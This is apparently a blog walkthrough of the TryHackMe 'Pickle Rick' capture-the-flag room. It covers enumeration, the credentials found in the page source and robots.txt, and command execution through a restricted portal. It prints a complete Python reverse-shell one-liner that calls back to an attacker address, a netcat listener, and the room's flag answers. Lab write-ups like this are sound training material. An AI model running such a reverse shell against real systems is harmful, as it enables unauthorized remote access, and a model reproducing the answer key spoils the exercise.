---
title: "Pickle Rick: Web Enumeration and Command Execution"
date: 2026-06-05 14:38:36 +0000
permalink: /posts/pickle-rick-thm-walkthrough/
categories: [CTF, Web Security]
tags: [tryhackme, enumeration, command-execution, linux]
description: "A TryHackMe Pickle Rick walkthrough using web enumeration, exposed credentials, constrained command execution, and a lab shell."
image:
  path: /assets/img/posts/ctf-pickle-rick-cover.png
  alt: Glowing green clue jar beside a terminal in a dim lab
---

This walkthrough covers the TryHackMe **Pickle Rick** room. The target is a disposable lab machine; replace `<TARGET_IP>` and `<ATTACKER_IP>` with the addresses assigned to your room and VPN connection.

## Enumerate the target

Nmap found SSH on port `22` and Apache on port `80`. The page source exposed the username `R1ckRul3s`. Directory discovery found `robots.txt`, an `assets` directory, and `login.php`.

The `robots.txt` file contained `Wubbalubbadubdub`. I tested it as the password for the discovered account and reached the room’s command portal.

## Read the first two ingredients

The portal restricted which commands could run. I used Python to read the clue file:

```bash
python3 -c 'print(open("clue.txt").read())'
```

The clue revealed the first ingredient, `mr. meeseek hair`, and pointed to a second ingredient in Rick’s home directory. Reading that file revealed `1 jerry tear`.

## Get a shell and finish the room

My notes use a Python reverse shell to connect back to the attacker listener. In the command below, substitute your lab VPN address for `<ATTACKER_IP>`:

```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<ATTACKER_IP>",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

Start the listener in the lab VPN environment:

```bash
nc -lvnp 4444
```

The resulting shell exposed the final ingredient, `fleeb juice`, completing the room.

## Takeaway

Small clues in page source and `robots.txt` can connect reconnaissance to an authenticated path. When testing command execution, keep the target and callback inside the authorized lab environment.
